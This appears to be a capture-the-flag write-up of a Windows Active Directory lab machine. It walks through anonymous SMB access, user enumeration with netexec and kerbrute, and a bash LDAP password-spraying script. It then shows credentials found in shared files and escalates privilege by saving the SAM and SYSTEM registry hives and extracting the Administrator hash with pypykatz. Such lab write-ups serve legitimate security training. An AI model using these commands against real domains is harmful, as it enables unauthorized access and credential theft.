Windows
open ports: 53,88,135,139,389,445,464,593,636,3268,3269,5985,61550

![](images/Pasted%20image%2020240929204920.png)

![](images/Pasted%20image%2020240929205010.png)
![](images/Pasted%20image%2020240929205033.png)

* It doesn't seem to be any web page anywhere...
  ![](images/Pasted%20image%2020240929211633.png)
* The only http response comes from the port 5985 (winrm)
* The SMB port is open
* I can access to the SMB service as anonymous and there are some shared resources
* I found a shared path via **smbclient** named HR
* I had reading permissions on this path so I found a file "Notice from HR.txt" which I downloaded
![](images/Pasted%20image%2020240929214622.png)
And I got a password!

?:Cicada$M6Corpb*@Lp#nZp!8

For the moment I don't know whose password is this (I don't have any system user)

I tried username enumeration using netexec with the parameter "--rid-brute" to brute force users in the Active Directory system:

- netexec smb 10.10.11.35 -u guest -p '' --rid-brute

And I got some usernames. Now it's time to see to whom does this last password belong to.

USERNAMES:
`Administrator@cicada.htb`
`Guest@cicada.htb`
`krbtgt@cicada.htb`
`CICADA-DC$@cicada.htb`
`john.smoulder@cicada.htb`
`sarah.dantelia@cicada.htb`
`michael.wrightson@cicada.htb`
`david.orelious@cicada.htb`
`emily.oscars@cicada.htb`
`Administrator`
`Guest`
`krbtgt`
`CICADA-DC$`
`john.smoulder`
`sarah.dantelia`
`michael.wrightson`
`david.orelious`
`emily.oscars`

First I validated the existance of these users by using "kerbrute"
- kerbrute userenum --dc 10.10.11.35 -d cicada.htb users.txt

And I found out the most of them exist, now I have to enumerate the password.
First I tried to connect to SMB and WinRM with both crackmapexec and netexec but non of them worked at all so I tought there must be other authentication system somewhere...

And there was. I noticed **ldap** running on port 3268, but neither crackmapexec nor netexec have a functionality for **ldap** so I tried something different...

I created a custom **ldap** scanner with bash scripting:
`#!/bin/bash`

`#Colours`
`greenColour="\e[0;32m\033[1m"`
`endColour="\033[0m\e[0m"`
`redColour="\e[0;31m\033[1m"`
`blueColour="\e[0;34m\033[1m"`
`yellowColour="\e[0;33m\033[1m"`
`purpleColour="\e[0;35m\033[1m"`
`turquoiseColour="\e[0;36m\033[1m"`
`grayColour="\e[0;37m\033[1m"`

`LDAP_SERVER="ldap://10.10.11.35"`
`BASE_DN="dc=cicada,dc=htb"`
`LDAP_PASSWORD='Cicada$M6Corpb*@Lp#nZp!8'   # Usa una contraseña válida para cada usuario`

`for user in $(cat users.txt); do`
    `echo "Verificando usuario: $user"`

    `# Construye el DN del usuario`
    `LDAP_BIND_DN="$user@cicada.htb"  # Cambia esto si el DN de tus usuarios es diferente`

    `# Realiza la búsqueda LDAP`
    `ldapsearch -x -H "$LDAP_SERVER" -D "$LDAP_BIND_DN" -w "$LDAP_PASSWORD" -b "$BASE_DN" "(sAMAccountName=$user)" | grep -q "dn:"`

    `if [ $? -eq 0 ]; then`
        `echo -e "${greenColour}Usuario $user encontrado.${endColour}"`
    `else`
        `echo -e "${redColour}Usuario $user NO encontrado.${endColour}"`
    `fi`
`done`

And that's how I identified the user "michael.wrightson" to be using the last password above:

`michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8`

Once I got this valid credential I accessed via SMB to the shared content and dumped every file but I didn't find anything useful so I figured out something...

After diving into SMB shared resources I tought it was a good idea trying to dump the ldap server therefore making reports with the tool and using:

`ldapdomaindump ldap://10.10.11.35 -u 'cicada\michael.wrightson' -p 'Cicada$M6Corpb*@Lp#nZp!8'`

And then I got all the reports, among them the **domain_users.json** file
which has another password as a commentary in the file.

`david.orelious:aRt$Lp#7t*VQ!3`

This new user has almost complete access to the shared resources via SMB, including the **DEV** folder (which was inaccessible before)

There was an interesting backup powershell script inside the DEV directory, I downloaded it locally and it had Credentials for another user:

`emily.oscars:Q!3@Lp#M6b*7t*Vt`

And these ones are valid for a connection via WinRM. so I connected using **evil-winrm** and that's how I got the user.txt flag.

==**PRIVILEGE ESCALATION**==

the user **emily.oscars** has a dangerous privilege to backup any file in the system either if it has admin privileges or not:
![](images/Pasted%20image%2020240930233357.png)

So I can use that to make a copy of the necessary files to build the Administrator hash up after the backup. And I did so with:
`cd /`
`mkdir Temp`
`reg save hklm\\sam c:\\Temp\\sam`      ==# Both the sam and system regs are necessary to build the final hash== 
`reg save hklm\\system c:\\Temp\\system` 

`cd Temp`
`download sam`   ==# I downloaded locally both files (Remote command environment needed), I used evil-winrm==
`download system`

`pypykatz registry --sam sam system`   # I used pypykatz locally to get the admin hash from the sam and system files from the previous backup.

![](images/Pasted%20image%2020240930234151.png)

The selected part corresponds to the hash format that is valid for an **evil-winrm** connection:

![](images/Pasted%20image%2020240930235001.png)
GG !

<h1 style="background-color: green; text-align: center; color: white">TAGS</h1>

- Sistema: Windows
- Dificultad: Easy
- Active Directory
- smb
- smbclient
- winrm
- netexec
- kerbrute
- ldapsearch
- ldapEnum.sh
- ldapdomaindump
- Priv: SeBackupPrivilege
- pypykatz
